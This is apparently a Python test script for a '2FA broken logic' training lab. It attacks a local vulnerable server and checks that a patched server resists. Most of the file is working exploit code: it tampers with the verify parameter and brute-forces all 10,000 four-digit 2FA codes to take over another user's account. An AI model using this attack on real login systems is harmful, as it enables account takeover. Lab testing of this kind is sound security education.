#!/usr/bin/env python3
"""Verify the full attack chain for the '2FA broken logic' lab.

Chain:
1. Login as wiener -> get session cookie + stage-1 (pending 2FA).
2. GET /login2?verify=carlos  -> server generates a 2FA code for CARLOS.
3. Read carlos's code from the simulated email server (sanity check that
   the code exists) — but we will NOT use it; we brute-force instead.
4. POST /login2 with verify=carlos and brute-force mfa-code 0000..9999
   until 302 (the vulnerable server checks the code against `verify`,
   not the session user).
5. GET /my-account with the same session -> 200 "carlos" -> SOLVED.
6. Secure server: same attack with verify=carlos must FAIL (session user
   is wiener, so carlos's code is never accepted).
"""
import os
import re
import socket
import sys

VULN_PORT = int(os.environ.get('VULN_PORT', '6700'))
SECURE_PORT = int(os.environ.get('SECURE_PORT', '6701'))
HOST = os.environ.get('HOST', '127.0.0.1')

PASS = 0
FAIL = 0


def check(name, ok, detail=''):
    global PASS, FAIL
    if ok:
        PASS += 1
        print(f'[OK]   {name}' + (f' -- {detail}' if detail else ''))
    else:
        FAIL += 1
        print(f'[FAIL] {name}' + (f' -- {detail}' if detail else ''))


class Conn:
    def __init__(self, port):
        self.sock = socket.create_connection((HOST, port), timeout=10)
        self.buf = b''

    def _fill(self):
        chunk = self.sock.recv(65536)
        if not chunk:
            raise ConnectionError('closed')
        self.buf += chunk

    def read_line(self):
        while b'\r\n' not in self.buf:
            self._fill()
        line, self.buf = self.buf.split(b'\r\n', 1)
        return line

    def read_exact(self, n):
        while len(self.buf) < n:
            self._fill()
        data, self.buf = self.buf[:n], self.buf[n:]
        return data

    def read_head(self):
        status = self.read_line()
        code = int(status.split(b' ')[1])
        headers = {}
        while True:
            line = self.read_line()
            if not line:
                break
            k, _, v = line.partition(b':')
            headers[k.decode().strip().lower()] = v.decode().strip()
        return code, headers

    def read_body(self, headers):
        if 'content-length' in headers:
            return self.read_exact(int(headers['content-length']))
        if headers.get('transfer-encoding', '').lower() == 'chunked':
            data = b''
            while True:
                size_line = self.read_line()
                size = int(size_line.split(b';')[0], 16)
                if size == 0:
                    self.read_line()
                    break
                data += self.read_exact(size)
                self.read_line()
            return data
        return b''

    def request(self, method, path, body=b'', headers=None):
        hdrs = {'Host': f'{HOST}:{VULN_PORT}', 'Connection': 'close'}
        if headers:
            hdrs.update(headers)
        if body:
            hdrs['Content-Length'] = str(len(body))
        raw = f'{method} {path} HTTP/1.1\r\n'.encode()
        for k, v in hdrs.items():
            raw += f'{k}: {v}\r\n'.encode()
        raw += b'\r\n' + body
        self.sock.sendall(raw)
        code, h = self.read_head()
        b = self.read_body(h)
        return code, h, b

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def login(port, user, pw):
    c = Conn(port)
    code, h, b = c.request('POST', '/login',
                           body=f'username={user}&password={pw}'.encode(),
                           headers={'Content-Type': 'application/x-www-form-urlencoded'})
    cookie = None
    sc = h.get('set-cookie', '')
    m = re.search(r'session=([^;]+)', sc)
    if m:
        cookie = m.group(1)
    c.close()
    return code, cookie


def gen_mfa_for_carlos(port, cookie):
    """GET /login2?verify=carlos — vulnerable server generates carlos's MFA."""
    c = Conn(port)
    code, h, b = c.request('GET', '/login2?verify=carlos',
                           headers={'Cookie': f'session={cookie}'})
    c.close()
    return code, b


def read_email(port, user):
    c = Conn(port)
    code, h, b = c.request('GET', f'/email?user={user}')
    c.close()
    return b.decode('utf-8', 'replace').strip()


def brute_force_2fa(port, cookie, verify_user, max_tries=10000):
    """POST /login2 with verify=verify_user, brute-force mfa-code.

    Returns (code, headers, body, found_code) of the first 302 response.
    """
    c = Conn(port)
    for i in range(max_tries):
        mfa = f'{i:04d}'
        body = f'verify={verify_user}&mfa-code={mfa}'.encode()
        c.sock.sendall(
            f'POST /login2 HTTP/1.1\r\nHost: {HOST}\r\n'
            f'Cookie: session={cookie}\r\n'
            f'Content-Type: application/x-www-form-urlencoded\r\n'
            f'Content-Length: {len(body)}\r\nConnection: keep-alive\r\n\r\n'.encode()
            + body
        )
        code, h = c.read_head()
        b = c.read_body(h)
        if code == 302:
            c.close()
            return code, h, b, mfa
    c.close()
    return None, {}, b'', None


def my_account(port, cookie):
    c = Conn(port)
    code, h, b = c.request('GET', '/my-account',
                           headers={'Cookie': f'session={cookie}'})
    c.close()
    return code, b


def main():
    print('=== Lab: 2FA broken logic (PRACTITIONER) ===')
    print(f'vuln={HOST}:{VULN_PORT}  secure={HOST}:{SECURE_PORT}\n')

    # --- VULNERABLE SERVER ---
    code, cookie = login(VULN_PORT, 'wiener', 'peter')
    check('Login as wiener -> session cookie', code == 302 and cookie is not None,
          f'code={code} cookie={cookie}')

    code, body = gen_mfa_for_carlos(VULN_PORT, cookie)
    check('GET /login2?verify=carlos -> 2FA page for carlos (code generated)',
          code == 200, f'code={code}')

    inbox = read_email(VULN_PORT, 'carlos')
    check('Simulated email server shows a code for carlos', inbox not in ('', '(no codes)'),
          f'inbox={inbox!r}')

    code, h, b, found = brute_force_2fa(VULN_PORT, cookie, 'carlos')
    check('Brute-force POST /login2 verify=carlos -> 302 (2FA bypassed)',
          code == 302 and found is not None, f'code={code} found_mfa={found}')

    code, body = my_account(VULN_PORT, cookie)
    check("GET /my-account -> carlos's account page",
          code == 200 and b'carlos' in body.lower(),
          f'code={code} has_carlos={b"carlos" in body.lower()}')

    # --- SECURE SERVER (same attack must fail) ---
    code, cookie_s = login(SECURE_PORT, 'wiener', 'peter')
    check('Secure: login as wiener', code == 302 and cookie_s is not None, f'code={code}')

    gen_mfa_for_carlos(SECURE_PORT, cookie_s)  # harmless on secure server
    code, h, b, found = brute_force_2fa(SECURE_PORT, cookie_s, 'carlos', max_tries=200)
    # On secure server, verify=carlos is ignored; session user is wiener,
    # so carlos's code never matches -> never 302 within 200 tries (and even
    # full 10000 would only find wiener's code, not carlos's).
    check('Secure: brute-force verify=carlos never yields 302 (verify ignored)',
          code != 302, f'code={code}')

    code, body = my_account(SECURE_PORT, cookie_s)
    check('Secure: /my-account still not carlos', not (code == 200 and b'carlos' in body.lower()),
          f'code={code}')

    print('\n' + '=' * 40)
    print(f'RESULT: {"SOLVED" if FAIL == 0 else "FAILED"} ({PASS} passed, {FAIL} failed)')
    print('=' * 40)
    sys.exit(0 if FAIL == 0 else 1)


if __name__ == '__main__':
    main()
